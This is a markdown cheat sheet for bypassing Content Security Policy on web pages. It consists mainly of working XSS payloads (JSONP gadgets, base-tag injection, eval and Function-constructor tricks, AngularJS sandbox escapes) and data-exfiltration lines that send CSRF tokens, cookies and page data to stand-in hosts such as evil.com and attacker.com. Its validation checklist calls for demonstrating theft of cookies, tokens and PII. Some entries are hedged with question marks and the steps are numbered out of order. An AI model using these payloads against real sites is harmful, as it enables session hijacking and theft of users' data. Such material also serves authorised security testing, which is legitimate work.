# 🔒 CSP Bypass Decision Table

When Content Security Policy blocks your script execution.

## Step 1: Read the CSP

Check response headers for `Content-Security-Policy`. Key directives:

| Directive | Controls | Bypass target |
|:---|:---|:---|
| `script-src` | Where scripts can load from | Primary bypass target |
| `default-src` | Fallback for all directives | If script-src absent, this applies |
| `style-src` | Stylesheet sources | CSS injection for data exfil |
| `img-src` | Image sources | Exfil channel via img src |
| `connect-src` | Fetch/XHR destinations | Data exfil via fetch |
| `base-uri` | Base URL for relative paths | Base tag injection |
| `frame-ancestors` | Who can iframe the page | Clickjacking protection |

## Step 2: Bypass by CSP Configuration

### `script-src 'self'`
| Technique | How |
|:---|:---|
| Upload JS file | Upload `.js` file to same origin (e.g., avatar, attachment), reference it |
| JSONP endpoint | Find `callback=` parameter on same-origin API, use as script gadget |
| Angular/Vue template | If framework loaded from self, use template injection |
| Service worker | Register SW from same origin to intercept and modify responses |

### `script-src 'unsafe-inline'`
| This means... | Action |
|:---|:---|
| Inline scripts allowed | Standard XSS payloads work. No bypass needed |

### `script-src 'nonce-xxx'`
| Technique | How |
|:---|:---|
| Nonce reuse | Check if nonce is static across requests (implementation error) |
| Nonce prediction | Check if nonce is based on timestamp or sequential |
| Base tag injection | If `base-uri` is not restricted, inject base tag to control relative script paths |
| Dangling markup | Inject unclosed tag that captures nonce from page |

### `script-src 'strict-dynamic'`
| Technique | How |
|:---|:---|
| Existing trusted script | If a trusted script uses `createElement('script')`, your injected code inherits trust |
| DOM clobbering | Clobber variables used by trusted scripts to redirect their behavior |
| Prototype pollution | Pollute Object.prototype to affect trusted script behavior |

### CSP Missing Entirely
| This means... | Action |
|:---|:---|
| No CSP header | All XSS payloads work. Focus on finding injection points |

## Step 3: Non-Script Exfiltration (When Scripts Are Fully Blocked)

| Channel | Technique | Data extracted |
|:---|:---|:---|
| CSS injection | `input[value^="a"]{background:url(//evil/a)}` | Character-by-character extraction |
| Meta refresh | `<meta http-equiv="refresh" content="0;url=//evil/?data=X">` | Redirect with data |
| DNS prefetch | `<link rel="dns-prefetch" href="//data.evil.com">` | Exfil via DNS |
| Image source | `<img src="//evil/?cookie=X">` | If img-src allows wildcard |
| Form action | `<form action="//evil/"><input name="data">` | If form-action not restricted |



## Step 2b: Advanced CSP Bypass Techniques (20+)

### `script-src 'self'` Bypasses
| # | Technique | Payload/Example |
|:---|:---|:---|
| 1 | JSONP gadget on same origin | `<script src="https://target.com/api/jsonp?callback=alert(1)//">` |
| 2 | Upload JS file (profile pic, attachment) | Upload `.js` file, reference URL in script src |
| 3 | Directory traversal in CDN path | `<script src="/../../../uploads/evil.js">` |
| 4 | Relative path confusion | `<script src="/api/../../static/../../uploads/evil.js">` |
| 5 | Angular.js sandbox escape (legacy) | `{{constructor.constructor('alert(1)')()}}` |
| 6 | Polyglot file (valid image + JS) | `<script src="/uploads/avatar.jpg">` (PHP polyglot that returns JS) |
| 7 | Self-XSS via trusted script gadget | `<script src="/static/app.js">` that reads `location.hash` and `eval()` it |
| 8 | Base tag injection | `<base href="https://attacker.com/"><script src="/static/app.js">` loads from attacker |
| 9 | CRLF injection in `src` param | `<script src="/x/..%0d%0a%0d%0aalert(1)//">` |
| 10 | Existing `<link rel="import">` (deprecated) | Import HTML with inline script |

### `script-src 'unsafe-eval'` Bypasses
| # | Technique | Payload/Example |
|:---|:---|:---|
| 1 | eval() with encoded payload | `<script>eval(atob('YWxlcnQoMSk='))</script>` |
| 2 | Function constructor | `<script>new Function('alert(1)')()</script>` |
| 3 | setTimeout string | `<script>setTimeout('alert(1)')</script>` |
| 4 | setInterval string | `<script>setInterval('alert(1)',100)</script>` |
| 5 | Web Worker | `<script>new Worker('data:text/javascript,alert(1)')</script>` |
| 6 | import() dynamic import | `<script>import('data:text/javascript,alert(1)')</script>` |

### `script-src 'strict-dynamic'` Bypasses
| # | Technique | Payload/Example |
|:---|:---|:---|
| 1 | Inject into trusted script's DOM | If trusted script does `document.createElement('script')`, your injected code inherits trust |
| 2 | DOM clobber trusted variables | `<img name="config" src=x><script>if(config.apiKey){eval(config.apiKey)}</script>` |
| 3 | Prototype pollution in trusted lib | Pollute `Object.prototype` property that trusted script reads |
| 4 | jQuery.html() with script | `<div><script>alert(1)</script></div>` via .html() bypasses strict-dynamic? |
| 5 | Angular element injection | `{{$on.constructor('alert(1)')()}}` in AngularJS context |

### `base-uri` Missing/Loose Bypass
| # | Technique | Payload/Example |
|:---|:---|:---|
| 1 | Base tag change | `<base href="https://attacker.com/"><script src="/js/app.js">` loads attacker JS |
| 2 | Base tag + form action | `<base href="https://attacker.com/"><form action="/login">` submits to attacker |
| 3 | Base tag + CSS/import | `<base href="https://attacker.com/"><link rel="stylesheet" href="/css/main.css">` |

### Data Exfiltration When Scripts Fully Blocked
| # | Technique | How it works |
|:---|:---|:---|
| 1 | CSS attribute selectors | `input[name="csrf"][value^="a"]{background:url(//evil/a)}` - leaks CSRF char by char |
| 2 | CSS @import/external font | `@import url(//evil.com/leak)` triggers CSS fetch with page content |
| 3 | Meta refresh redirect | `<meta http-equiv="refresh" content="0;url=//evil.com/steal?body=DATA">` |
| 4 | DNS prefetch | `<link rel="dns-prefetch" href="//data.evil.com">` |
| 5 | Preconnect hint | `<link rel="preconnect" href="//evil.com">` |
| 6 | Form action | `<form action="//evil.com/steal" method="GET"><input name="data">` + auto-submit |
| 7 | `<a>` ping attribute | `<a href="//evil.com" ping="//evil.com/track">` (triggers POST with page data) |
| 8 | `<iframe>` with src | `<iframe src="//evil.com/steal" width=0 height=0>` |
| 9 | `<embed>` tag | `<embed src="//evil.com/steal">` |
| 10 | `<object>` tag | `<object data="//evil.com/steal">` |
| 11 | `<link rel="stylesheet">` | If style-src allows * or attacker domain |
| 12 | `<link rel="preload">` | `<link rel="preload" href="//evil.com/steal" as="image">` |
| 13 | `<source>` in picture | `<picture><source srcset="//evil.com/steal" media="(min-width: 1px)">` |
| 14 | Navigation via Window.open | `<script>window.open('//evil.com/steal?'+document.cookie)</script>` if inline blocked? |
| 15 | `<img src>` based on CSP | If img-src is `*` or `data:` then use image requests |

## Step 5: CSP Decision Tree

```
Found CSP header?
|-- script-src present?
|   |-- 'none' -> No scripts execute (blocked completely, try data exfil)
|   |-- 'self' -> Look for JSONP, file upload gadgets
|   |-- 'unsafe-inline' -> Standard XSS works (no bypass needed)
|   |-- 'unsafe-eval' -> eval() based XSS works
|   |-- 'strict-dynamic' -> Need trusted script gadget or DOM clobbering
|   |-- 'nonce-xxx' -> Try nonce reuse/prediction, base tag injection
|   |-- 'hash-xxx' -> Can't bypass directly, look for other elements
|   |-- Specific domain list -> Any XSS in allowed domains?
|
|-- base-uri restricted? If not -> base tag injection
|-- object-src restricted? If not -> <object> embeds
|-- form-action restricted? If not -> form action to attacker
|-- frame-ancestors restricted? If not -> clickjacking
```

## Step 4: Validate

- [ ] Confirmed CSP directive that blocks your payload
- [ ] Bypass executes JavaScript in the page context
- [ ] Can demonstrate data extraction (cookie, token, PII)
- [ ] Bypass works in target's browser (not just your test browser)
